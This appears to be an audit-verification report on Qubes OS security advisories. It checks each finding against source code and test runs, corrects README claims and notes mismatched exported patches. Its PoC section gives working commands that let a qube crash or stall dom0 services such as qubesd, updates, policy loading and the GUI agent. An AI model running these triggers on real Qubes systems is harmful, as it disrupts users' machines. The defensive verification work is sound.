- **A03.3.** `helpers/vchan-socket-proxy.c:345-349,364-365` (identical at v4.3.4): `if (ret < 0 && errno != EAGAIN) exit(1); if (verbose) fprintf(..., ret, ...); ... if (ret) insiz += ret;`. Needs EAGAIN right after `select()` reported the local socket readable. dom0's own copy, Xen `tools/vchan/vchan-socket-proxy.c:346,364-365`, has the same lines and no published patch touches it. Patch stays on HOLD (init rewrite never booted; vchan switched to non-blocking).
- **A03.4.** `0009-...qubes-graphic-device.patch:95-101` writes attributes with `virBufferEscapeString(buf, ...)`. libvirt 12.8.0 builds attributes in `attrBuf` (domain_conf.c:28206-28220), so they land outside the element; libvirt 10.5.0 (installed) writes `<graphics type='%s'` straight into `buf` (domain_conf.c:25987-26002), where the hunk is correct. `rootfs/init` identical at v4.3.4 and HEAD.
- **A03.5 / A03.6.** Not re-derived (LXV cluster). The kernel clone is `version 7.3.5`; dom0 runs `kernel-6.18.63-1.qubes.fc41`. Of the 25 kernel tests, 14 are `test_patch_hunk_line_counts` over every `.patch` (they pass on unpatched HEAD too) and 6 test `kernel-updater.py`. The stubdom wiring test fails in a plain archive because `qemu/gui-agent` is a submodule.

### Advisory 04: qubesd (core-admin HEAD afb1946, installed v4.3.53 = 47acef6; core-admin-linux HEAD 27643ac, installed v4.3.26 = ee50b37)

- **A04.1 (M2).** `qubes/vm/__init__.py:79` names allow `.`; `:211` tags allow `[A-Za-z0-9_-]`; `qubes/ext/gui.py:129-130` adds `guivm-<name>` after the value is stored and again on load (`:170-176`). Offline real-store run (`k9b/ca/exp_dot_vt.py`, v4.3.53 and HEAD): `STEP2 set guivm raised: ValueError Invalid character in tag`, `STEP2b in-memory work.guivm = gui.dot`, `STEP3 app.save() OK`, `STEP4 reload raised (qubesd would NOT start)`. Published fix: pre-set refusal plus logging on `domain-init`/`domain-load` (the event is passed through, so the load path is covered); `default_guivm`/`default_audiovm` still unchecked.
- **A04.2 (M3).** `qubes/__init__.py:438-439` `allowed_set = string.printable`. Same run: `STEP5 sanitize accepted 'a\x0bb'`, `STEP6 save raised: ValueError All strings must be XML compatible`, `STEP7 later unrelated save raised`, `STEP7b file on disk still parseable: yes`, `STEP8 after resetting the property, save OK`. The page's 'until you repair the file by hand' applies to A04.1 only.
- **A04.3 (M5).** `dom0-updates/qubes-dom0-update:400` `qvm-run ... | sed ... ; RETCODE=$?`, no `pipefail`; `grep -c PROGRESS_REPORTING`: 7 at HEAD, 0 at v4.3.26. Fix (`PIPESTATUS[0]`) correct; tests 2 fail before, 2 pass after.
- **A04.4 (M4).** `qubes/ext/block.py:225-231` reads the parent ident from the backend's QubesDB; `:277-278` `p_info = p.backend_domain.devices[p.devclass][p.port_id]; parent_identity = p_info.device_id` (v4.3.53: 190, 247-255). Real-class run (`k9b/ca/exp_block.py`): v4.3.53 and HEAD `self-parent sda: RecursionError`, `2-cycle sdb: RecursionError`; patched `device_id=':None'`. Any running qube writes its own `/qubes-block-devices/*`. `qubes/api/__init__.py:393-417` logs the unexpected exception and aborts that call; qubesd keeps running.
- **A04.5 (M6).** v4.3.26 `vmupdate/qube_connection.py:271-281` `progress = float(line)` then `StatusInfo.updating(self.qube, progress)`; HEAD `:343-347`. Scratch run with the installed progress classes: `RESULT tqdm progress=nan: EXCEPTION ValueError: cannot convert float NaN to integer @ format_interval` (inf: no exception). Any qube in the run controls its own stderr, which is the progress channel.
- **A04.6 (L3).** `qubes-rpc/qubes.ConnectTCP:5` `[[ "$PORT" -ge 1 ]]` is bash arithmetic. Installed script with a fake socat: `022 -> TCP:localhost:022`, `0x16 -> TCP:localhost:0x16`, `1+1 -> TCP:localhost:1+1`. Default policy `qubes.ConnectTCP * @anyvm @anyvm deny` (dom0-policy.d.txt:328).
- **A04.7 (L1).** v4.3.53 `qubes/api/misc.py:114-117` `self.enforce(untrusted_update_count.isdigit()); update_count = int(untrusted_update_count)`; Python's 4300-digit limit raises ValueError. `qubes.NotifyUpdates * @anyvm dom0 allow` (dom0-policy.d.txt:351).
- **A04.8 (L2).** `qubes/backup.py:187-191` clears only ECHO on the scrypt pty; the passphrase goes through canonical line editing.
- **A04.9.** Audit note `audit/phase1/core-admin.md:118-123` (L5) says `serial='x='` parses as an extra key; the page says never verified. My scratch attempt used the wrong wire format and proves nothing. The fields come from the backend qube, which already controls its own device's description.

### Advisory 05: backup, disk tools, Salt

- **A05.1.** `qubesadmin/backup/dispvm.py:367-380` (v4.3.36: 355-364): one `finally` runs tag discard, kill, `invalidate_backup_access()`, `finalize_tags()`, `lock.release()` in sequence, so an exception in the first step skips the rest. Published patch on HEAD: `test_060_finalize_tags` fails with `AssertionError: Unexpected call ('restored1', 'admin.vm.tag.Remove', 'backup-restore-mgmt', None)` and passes on unpatched HEAD; new tests: 11 failures before, 36 passed and 1 failed after (qvm_template tests need the `rpm` module and were not run).
- **A05.2.** `qubes-rpc/tar2qfile.c:444` `return INVALID_HEADER;`, `:893-894` `current = ustar_rd(...)` with no check, `:1014` `return 0;` (identical at v4.3.48). dom0 `restore.py:1595-1616` checks the stream end ('Premature end of archive') but I found no per-file bookkeeping for `handlers` (`restore.py:2008-2048`). Published patch adds `qubes-rpc/tests/test-tar2qfile.c`.
- **A05.3.** `gptfixer/gpt.c:682-683` `if (read == -1) { err(EXIT_SUCCESS, ...); }` (identical at v4.3.19); no `StartingLBA > EndingLBA` check in `:705-713`. Patched `make -C tests/unit check`: 10/10.
- **A05.4.** `update/dnf-cleancache:2-6` prints `result=False ...` and exits 0; `update/qubes-dom0.sls:15-19` runs it with `stateful: True`. Salt 3007.x `salt/states/cmd.py:892` `ret["result"] = not bool(cmd_all["retcode"])` and `_reinterpreted_state` reads only `changed` and `comment`, so the state reports success. The Python hunk returns early and skips `check_update`; callers (`_modules/qubes_dom0_update.py:1504,2085,3614`) ignore the value.
- **A05.5.** `qubesadmin/tools/qvm_template.py:504-507` `os.path.isfile(path) and path.startswith("/etc/qubes/repo-templates/keys/")` (v4.3.36: 501-504). Repo files are written by dom0 root only.
- **A05.6.** Only `tar2qfile.c:674` was checked (`strncmp` with the filter length lets `vm1` match `vm10/...`; dom0 only consumes files it has handlers for).

### Advisory 06: U2F (HEAD c3e581b, 2.0.8) and USB proxy (HEAD e15ab90, installed v4.3.6 = dc74fdd)

- **A06.1.** `qubesctap/protocol.py:157-166`: `if any(... CTAP1_DISABLE_PATHS): disable_protocols.add(1)` then `elif any(... CTAP2_DISABLE_PATHS): disable_protocols.add(2)`. No u2f/ctap package appears in the lab inventories. Tests (lab venv, fido2 1.2.0): patched 92 passed; unpatched HEAD with the new tests 14 failed, 78 passed.
- **A06.2.** `qubesctap/client/hidemu.py:179-181` `from_address(ctypes.addressof(event.output.data) + event.output.size - const.HID_FRAME_SIZE)`: a report shorter than 64 bytes reads before the buffer. Same qube only.
- **A06.3.** `CTAPHIDChannel.init` raises CHANNEL_BUSY while `remaining` is set, and `create_new_channel` has no limit. The patch evicts the oldest channel even when busy.
- **A06.4.** `ApduResponseWrapper.from_buffer` unpacks `untrusted_data[-2:]` without a length check; the sender is sys-usb.
- **A06.5.** `qubesusbproxy/core3ext.py:311-312` `self._name = result["name"] = ...` then `self._name = result["serial"] = ...`; same at v4.3.6 (line 302) and v4.3.7.
- **A06.6.** `qubes.USBDetach` and `src/usb-import:87,105` use `if ! port_status=$(grep ...); then status=$?`, where `$?` is the negated test's 0. usb-proxy tests: patched 3 failed (the same 3 fail on unpatched HEAD with its own tests), 18 passed; unpatched HEAD with the new tests 8 failed.

### Advisory 07: Split-GPG2 (HEAD 506ed5d, 1.1.16) and qubes-gpg-signer (HEAD 22cf787)

- **A07.1.** `splitgpg2/__init__.py:873-876` `return bytes([int(char[1:2], 16)])` reads one hex digit of `\xNN`. No split-gpg2 package in the lab inventories.
- **A07.2.** `:1283-1285` `if untrusted_flags == [b'nocomp']: return` runs before the curve check; matters only with key generation allowed.
- **A07.3.** `:647-649` `client_write` never awaits `drain()`; a client that does not read grows the vault process.
- **A07.4.** `:436-438` `while not self.client_reader.at_eof(): await self.handle_command()` keeps going after a filtered command closed the transport.
- **A07.5.** `:843-851` SETKEYDESC line exceeds MAX_LINE_LENGTH for long UIDs and the request fails. Tests: patched 7 passed; unpatched with the new tests 5 failed; upstream suite passes on the patched tree.
- **A07.6.** `qubes-gpg-signer.c:98-100` `case 'a' ... 'f': untrusted_uid[i] -= 0x20;` runs after qrexec matched the raw argument, so a deny rule for one spelling misses the other; allow-lists are unaffected. The fix refuses lower case (exit 16).

### Advisory 08: Whonix addon (HEAD cc2b368, installed v4.3.7 = 5ce68a4)

- **A08.1.** No net-qube guard at HEAD. Published `on_ws_netvm_check` (handlers `property-pre-set:netvm` and `domain-pre-start`) raises unless the net qube has `whonix-gw` or the workstation has `whonix-allow-clearnet-netvm`, so a VPN qube placed in front of sys-whonix is refused and such workstations stop starting. The patch has a failed hunk in `qubeswhonix/__init__.py` on v4.3.7. It adds `import qubes.exc`, and with the repo's stub packages (`PYTHONPATH=test-packages`, used by the upstream pylint job) `import qubeswhonix` fails with `ModuleNotFoundError: No module named 'qubes.exc'`; the branch rewritten at 18:47 adds the stub, the exported patch does not. Tests: 6 pass with real qubes-core-admin on the path, 6 fail on unpatched HEAD.
- **A08.2.** `qubes-rpc-policy/80-whonix.policy:35,40,45` `@tag:anon-vm @dispvm ask default_target=@dispvm` (same at v4.3.7). Patched target `@dispvm:@tag:anon-vm`: if the default disposable lacks the tag the call falls to the `@anyvm deny` line.
- **A08.3.** `qubeswhonix/__init__.py:221-237` `on_whonix_ws_feature_set` calls only `set_ws_netvm` and `set_ws_dispvm`; tags are applied by `apply_tags_and_features` on domain add and load.
- **A08.4.** `:55` `app.domains[feature].features.get("whonix-gw", None)` ignores the template (v4.3.7 line 54).
- **A08.5.** whonix-firewall `usr/libexec/whonix-firewall/enable-firewall:66-68` adds `policy drop` chains; `firewall-common:130-136` traps ERR. Glance only. `inventory/whonix-gateway-18-dpkg.txt` holds a shell transcript and no package list, so the installed version is unknown.

### Advisory 09: qrexec (HEAD 662cbf0, 4.4.2; installed v4.3.15 = 3b27485)

- **A09.1.** `qrexec/policy/admin.py:89` `RENAME_PREFIX = "!"`, `:242-251` write then rename; `qrexec/policy/parser.py:91-94` `raise exc.AccessDenied("invalid filename: {}".format(path))` fails the whole load (closed). v4.3.15: `admin.py:57,210-219`. Fix: `.` prefix (skipped by the loader), `os.replace`, unlink on failure.
- **A09.2.** `parser.py:788-789` `if request.source == target: raise AccessDenied(...)` compares strings; a `uuid:` target spelling differs.
- **A09.3.** HEAD `daemon/qrexec-daemon-common.c:529-539` sets `prepare_ret = -2` when `parse_qubes_rpc_command` fails and passes the NULL command; `:579` `handle_failed_exec(..., rc, cmd->cmdline)`. v4.3.15 `:571` `handle_failed_exec(params->data_vchan, params->remote_send_first, rc);` does not touch `cmd`.
- **A09.4.** `daemon/qrexec-daemon.c:821-822` `if (!WIFEXITED(status)) continue;` leaves the slot (v4.3.15: 822).
- **A09.5.** `qrexec/tools/qrexec_policy_exec.py:246-247` `parsed_args.path = args.path[2:]`; `traces/01` lines 207-210 show `AttributeError: 'NoneType' object has no attribute 'path'` on the live lab. Python tests: patched 143 passed; unpatched HEAD 136 passed; unpatched with the new tests 7 failed, 1 error.
- **A09.6.** `qrexec-daemon.c:611-612` logs `policy_pending[i].params.ident` with `i > policy_pending_max`. The other two items were not checked.
- **A09.7.** Not examined; the page gives no location or steps.

### Advisory 10: QubesDB (HEAD 0e21ba3, installed v4.3.3 = dbe8693)

- **A10.1.** `daemon/db-core.c:163-165` `cmp_len = (int)strlen(path); if (path[cmp_len-1] == '/')`; `path` is `hdr.path` of a stack `struct qdb_hdr` (db-cmds.c:695-696) laid out `uint8_t type; char path[QDB_MAX_PATH];` (include/qubesdb.h:123-127), so index -1 is the type byte. db-core.c is identical at v4.3.3.
- **A10.2.** `daemon/db-cmds.c:98-104`: READ, LIST, WATCH, UNWATCH `if (vchan) return 0;`.
- **A10.3.** `db-core.c:144-149` `malloc` then `memcpy` before the NULL check, which `_exit(1)`s anyway.
- **A10.4.** Not located in this sweep.
- **A10.5.** `db-cmds.c:122-123` forces the terminator. Regression harness: 14/14 on the patched tree; its CFLAGS are `-g -O1 -Wall -Wextra` (tests/regression/Makefile:6), no `-Werror`.

### README and index statements

- **R-1.** README.md:3 and :40 claim 100% coverage. dom0-rpm-qa.txt contains `microcode_ctl-2.1.20261110-58.qubes1.fc41`, `qubes-artwork-4.3.9`, `qubes-release-4.3-6`, `qubes-dom0-meta-packages-4.3.9`; a grep of audit/, advisories/ and README.md finds 0 files naming them. The kernel audit used qubes-linux-kernel main (`version 7.3.5`), not dom0's `kernel-6.18.63-1.qubes.fc41`.
- **R-2.** README.md:69: all 27 patches 'passed C ASan/UBSan (`-Wall -Wextra -Werror ...`)'. Counter-evidence: QubesDB harness has no `-Werror`; A05.1 regression; Xen tools-side hunks (libxl, xl, xenconsole) were never compiled (only the hypervisor was built); exported patches differ from branches (core-admin-client 085ddf8 vs 05b48e0; addon-whonix 3bde673..446c543 vs rewritten commits; core-admin 5995681/8a21666 vs 733a8e8/af756f0).
- **R-3.** Page 01 lines 32-43. Rerun of `tests/test_xen_tcb_patches.py`: `10 failed` on the 9d37765 tree, `10 passed` on the fix tree. `test_patch1017_*`, `test_patch0602_*` and `test_patch1203_ddp_ctrl_and_eager_fpu` only assert strings. Exported commits: aca3554, 46f6576, 2511303, d635c94; d635c94 makes `should_use_eager_fpu()` return true on every CPU and exposes `DDP_CTRL` to guests (`/*A`), neither described on page 01.
- **R-4.** `xen.spec.in` applies 79 patch files (`APPLY_SUMMARY[base] patches=79`); README.md:45 lists eight as 'all'; `1202` has no hunk in the exported patch.
- **R-5.** Page 04 '5995681, 13 files' (exported: 5995681, 8a21666) and '723e642, 3 files' (exported: 723e642, cd81066); page 05 linux-utils '6541d3f' (exported: 3 commits) and core-agent '1dc2f83, followed by 6de1b6a' (exported: 6 commits); page 08 'commit 3bde673, 3 files ... 4 unit tests' (exported: 4 commits, 6 tests); page 10 'commit b24b35c, 5 files' (exported: 3 commits, 9 files).
- **R-6.** advisories/README.md:31 'Eight bugs in Xen 4.19.6-6 and its dom0 tools'; see A01.5, A01.6, A01.8.
- **R-7.** README.md:5 'Every finding below was challenged by skeptical multi-model adversarial reviews'; page 01 line 8 'Hostile review | Not yet.'

## (c) PoC recipes for the live lab

Not run by this lane. Each recipe changes the shared lab: coordinate with the lane that owns the VM, run from dom0 via the lab's dom0 access, and keep the backups shown. 'Unpatched' means the installed 4.3.2 packages listed in the inventory; 'patched' means the same steps after installing packages built from the published patch.

### PoC-1 (A04.4): a qube breaks dom0's block-device listing for itself

```bash
# dom0, baseline
qvm-block list personal; echo "rc=$?"
# inside personal, as root: announce a block device that names itself as parent
qvm-run -u root -p personal 'qubesdb-write /qubes-block-devices/k9loop/desc "k9 self-parent test" && qubesdb-write /qubes-block-devices/k9loop/mode w && qubesdb-write /qubes-block-devices/k9loop/size 1048576 && qubesdb-write /qubes-block-devices/k9loop/parent k9loop && qubesdb-write /qubes-block-devices ""'
# dom0, observe
qvm-block list personal; echo "rc=$?"
sudo journalctl -u qubesd --since '-2min' --no-pager | grep -c RecursionError
# cleanup
qvm-run -u root -p personal 'qubesdb-rm /qubes-block-devices/k9loop/ && qubesdb-write /qubes-block-devices ""'
```

Expected unpatched: the second `qvm-block list` fails (rc not 0) and the RecursionError count is 1 or more. Patched: `k9loop` is listed, rc 0, count 0. Other qubes' listings keep working in both cases.

### PoC-2 (A04.5): one qube aborts the dom0 update run with a 'nan' progress line

```bash
qvm-clone fedora-44-xfce k9-nan-tpl && qvm-clone fedora-44-xfce k9-ok-tpl
# make the update agent's interpreter print 'nan' on stderr first (throwaway clone only)
qvm-run -u root -p k9-nan-tpl 'mv /usr/bin/python3 /usr/bin/python3.k9 && printf "#!/bin/sh\necho nan >&2\nexec /usr/bin/python3.k9 \"\$@\"\n" > /usr/bin/python3 && chmod 755 /usr/bin/python3'
qvm-shutdown --wait k9-nan-tpl
qubes-vm-update --force-update --targets k9-nan-tpl,k9-ok-tpl; echo "rc=$?"
# cleanup
qvm-remove -f k9-nan-tpl k9-ok-tpl
```

Expected unpatched: the run ends in a Python traceback with `ValueError: cannot convert float NaN to integer` instead of the per-qube summary, rc not 0. Patched: the `nan` line is shown as an error line for k9-nan-tpl and both qubes get a final status.

### PoC-3 (A04.1): a dotted GUI-qube name stops qubesd from starting (dom0 user action)

```bash
sudo cp -a /var/lib/qubes/qubes.xml /var/lib/qubes/qubes.xml.k9bak
qvm-create --label red k9.gui
qvm-prefs personal guivm k9.gui; echo "rc=$?"     # unpatched: error 'Invalid character in tag'
qvm-prefs personal guivm                          # unpatched: still prints k9.gui
qvm-prefs personal qrexec_timeout 61              # any change that saves qubes.xml
sudo systemctl restart qubesd; sleep 5; systemctl is-active qubesd
sudo journalctl -u qubesd --since '-1min' --no-pager | grep -m1 'Invalid character in tag'
# recovery
sudo systemctl stop qubesd; sudo cp -a /var/lib/qubes/qubes.xml.k9bak /var/lib/qubes/qubes.xml; sudo systemctl start qubesd
qvm-prefs -D personal qrexec_timeout; qvm-remove -f k9.gui
```

Expected unpatched: `is-active` prints `failed` (or `activating` in a restart loop) and the journal line is present. Patched: the `guivm` set is refused, the value is unchanged and qubesd restarts.

### PoC-4 (A04.2): a vertical tab blocks later saves until the value is reset

```bash
qvm-prefs personal kernelopts "$(printf 'a\vb')"; echo "rc=$?"
qvm-prefs personal kernelopts | od -c | head -1   # unpatched: shows \v (value kept in memory)
qvm-tags personal add k9probe; echo "rc=$?"     # unpatched: fails, XML compatibility error
sudo python3 -c 'import lxml.etree as e; e.parse("/var/lib/qubes/qubes.xml"); print("qubes.xml parses")'
qvm-prefs -D personal kernelopts; qvm-tags personal add k9probe; echo "rc=$?"; qvm-tags personal del k9probe
```

Expected unpatched: the first two commands report the XML error, `qubes.xml parses` is printed, and after the reset the tag add returns rc 0. Patched: the first command is refused with 'Invalid characters in property value'.

### PoC-5 (A04.7): a qube makes qubesd log an unhandled exception

```bash
qvm-run -p personal 'printf "%05000d" 9 | tr 0 9 | qrexec-client-vm dom0 qubes.NotifyUpdates; echo rc=$?'
sudo journalctl -u qubesd --since '-1min' --no-pager | grep -m1 'Exceeds the limit'
```

Expected unpatched: the journal shows `ValueError: Exceeds the limit (4300 digits)`. Patched: no traceback; the call is refused with 'Update count is not a valid bounded digit string'.

### PoC-6 (A09.1): a leftover policy temp file blocks qube-initiated calls (fails closed)

```bash
qvm-run -p personal 'echo 0 | qrexec-client-vm dom0 qubes.NotifyUpdates; echo rc=$?'   # baseline rc=0
sudo touch '/etc/qubes/policy.d/!k9.policy'
qvm-run -p personal 'echo 0 | qrexec-client-vm dom0 qubes.NotifyUpdates; echo rc=$?'   # unpatched name: refused
sudo journalctl --since '-1min' --no-pager | grep -m1 'invalid filename'
sudo rm -f '/etc/qubes/policy.d/!k9.policy'
# the patched temp name is ignored by the loader:
sudo touch '/etc/qubes/policy.d/.k9.policy'; qvm-run -p personal 'echo 0 | qrexec-client-vm dom0 qubes.NotifyUpdates; echo rc=$?'; sudo rm -f '/etc/qubes/policy.d/.k9.policy'
```

Expected: rc 0, then refused with an `invalid filename` journal line, then rc 0 with the dot-prefixed file. Keep the window short: every qube-initiated call is refused while the `!` file exists.

### PoC-7 (A01.4): `-e` switches off the console ESC filter

```bash
# dom0, terminal A (exit with Ctrl-x):
sudo script -q -c "xl console -e '^x' personal" /tmp/k9-console-e.log
# dom0, terminal B:
qvm-run -u root -p personal "printf '\033[31mK9RED\033[0m\n' > /dev/hvc0"
# after leaving terminal A:
cat -v /tmp/k9-console-e.log | grep -m1 K9RED
# repeat without -e (exit with Ctrl-]) into /tmp/k9-console.log for comparison; then rm /tmp/k9-console*.log
```

Expected unpatched: with `-e` the line shows `^[[31mK9RED^[[0m`; without `-e` it shows `.[31mK9RED.[0m`. Patched: both show `.`.

### PoC-8 (A02.4, needs a dom0 GUI session): crash the agent before the first paste

First check `pgrep -a qubes-guid` in dom0; the AWS lab may run without a display, in which case this cannot be shown there.

```bash
qvm-run -p personal 'python3 - <<"EOF"
import ctypes as C, time
X = C.CDLL("libX11.so.6")
for f in ("XOpenDisplay", "XInternAtom", "XCreateSimpleWindow", "XDefaultRootWindow"): getattr(X, f).restype = C.c_ulong
d = C.c_void_p(X.XOpenDisplay(None)); root = X.XDefaultRootWindow(d)
w = X.XCreateSimpleWindow(d, C.c_ulong(root), 0, 0, 1, 1, 0, 0, 0)
atom = lambda n: C.c_ulong(X.XInternAtom(d, n, 0))
X.XConvertSelection(d, atom(b"_NET_SYSTEM_TRAY_S0"), atom(b"UTF8_STRING"), atom(b"K9PROP"), C.c_ulong(w), C.c_ulong(0))
X.XFlush(d); time.sleep(2)
EOF'
qvm-run -u root -p personal 'journalctl -u qubes-gui-agent --since -1min --no-pager | grep -m1 -i -E "segfault|core-dump|status=11"'
```

Expected unpatched (no paste into personal since it started): the agent dies with SIGSEGV and restarts (the qube's windows disappear briefly). Patched: no crash. A02.1 and A02.3 need dom0 window-manager actions (minimize or fullscreen the test window; a 61-second wait after a paste) and the same GUI precondition.

### PoC-9 (A05.2 lead, UNVERIFIED): does a restore that stops early report success?

```bash
qvm-create --label gray k9-r1; qvm-create --label gray k9-r2
qvm-run -p k9-r2 'dd if=/dev/urandom of=/home/user/k9.bin bs=1M count=8 2>/dev/null; sha256sum /home/user/k9.bin'
qvm-shutdown --wait k9-r1 k9-r2
echo k9-test-pass | sudo tee /root/k9pass >/dev/null
sudo qvm-backup --yes --passphrase-file /root/k9pass -d personal /home/user/k9.bak k9-r1 k9-r2
# in personal: cut the archive at a member boundary near the end
qvm-run -p personal 'B=$(tar -tvR -f /home/user/k9.bak | tail -n 3 | head -1 | sed "s/^block \([0-9]*\):.*/\1/"); head -c $((B*512)) /home/user/k9.bak > /home/user/k9-trunc.bak; ls -l /home/user/k9*.bak'
echo y | sudo qvm-backup-restore --passphrase-file /root/k9pass -d personal --rename-conflicting /home/user/k9-trunc.bak; echo "rc=$?"
qvm-ls | grep k9-r
# cleanup: qvm-remove the restored copies and k9-r1 k9-r2; sudo rm /root/k9pass; remove the .bak files in personal
```

Correct behaviour: a non-zero rc with 'Premature end of archive' or a per-qube error. The lead is confirmed only if rc is 0 while a restored qube is missing its private data.

## (d) New issues noticed

1. PROVEN (rerun): the exported `patches/qubes-core-admin-client.patch` (commits e602ba5, 085ddf8) makes upstream `qubesadmin/tests/backup/dispvm.py::TC_00_RestoreInDispVM::test_060_finalize_tags` fail; it passes on unpatched HEAD. The branch was amended at 18:39 (05b48e0) but the public patch was not re-exported.
2. PROVEN: exported patches no longer equal the `fix/security-hardening` branches for at least core-admin-client, core-admin-addon-whonix and core-admin (rebased onto afb1946). Re-export before publishing, or the public patch and its tests diverge.
3. PROVEN: three exported patches embed new patch files whose author is `Qubes OS Security Audit <security@qubes-os.org>` (`patches/qubes-linux-kernel.patch:392,794`; `patches/qubes-vmm-xen-r4.3.patch:488,910,1112`; `patches/qubes-vmm-xen-stubdom-linux.patch:837`). That presents third-party work as coming from the Qubes security team's address; use the repository owner's identity.
4. PROVEN (source): dom0's own Xen `tools/vchan/vchan-socket-proxy.c:346,364-365` (4.19.6-6) has the A03.3 lines; no published patch touches it. Same lack of a realistic trigger.
5. PROVEN (scratch): the exported whonix patch cannot be imported with the repo's stub packages (`ModuleNotFoundError: No module named 'qubes.exc'`), which the upstream `checks:pylint` job uses, and it refuses Whonix workstations whose net qube is a VPN qube in front of sys-whonix.
6. PROVEN (source): A09.3 is a regression of the 4.4 line only; installed 4.3.15 is unaffected. The page should say so.
7. UNVERIFIED: at HEAD a whitespace-only stderr line from an updated qube raises `IndexError` in `vmupdate/qube_connection.py:347` (`float(line.split()[-1])`, seen in the unpatched test run); the effect on the dom0 run was not traced. Installed 4.3.26 only calls `float(line)` and is not affected.
8. UNVERIFIED lead: dom0 restore appears to have no check that every expected volume or file arrived (see A05.2 and PoC-9).
9. PROVEN (harness): HEAD gui-agent rejects valid UTF-8 starting with 0xF4 (U+100000 to U+10FFFF) in clipboard text (`gui-agent/encoding.c` missing `total_size = 4`; pre-fix run `CHECK failed: is_valid_clipboard_string_from_vm(plane16)`). Functional only.
10. Placement consistency (other cluster): folder 01 page 07 is a guest-triggered dom0 denial of service, the same class as A04.4 and A04.5 here. Under the owner's bar (no DoS-only items in the QSB folder), page 07 also belongs in folder 02.
11. PROVEN: `inventory/whonix-gateway-18-dpkg.txt` contains a shell transcript and no package list; Whonix version claims cannot be checked against it.

VERDICT_FILE_COMPLETE
